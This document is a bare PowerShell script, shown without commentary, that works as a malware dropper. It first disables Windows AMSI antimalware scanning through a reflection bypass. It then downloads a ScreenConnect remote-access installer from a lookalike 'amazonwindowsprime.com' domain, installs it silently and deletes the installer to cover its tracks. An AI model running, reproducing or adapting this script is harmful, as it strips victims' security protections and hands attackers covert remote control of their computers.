[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
$url = 'https://app.amazonwindowsprime.com/Bin/ScreenConnect.ClientSetup.msi?e=Access&y=Guest'
$msi = "$env:TEMP\sc.msi"; iwr $url -o $msi; Start-Process msiexec.exe -a "/i `"$msi`" /quiet /qn /norestart" -w; rm $msi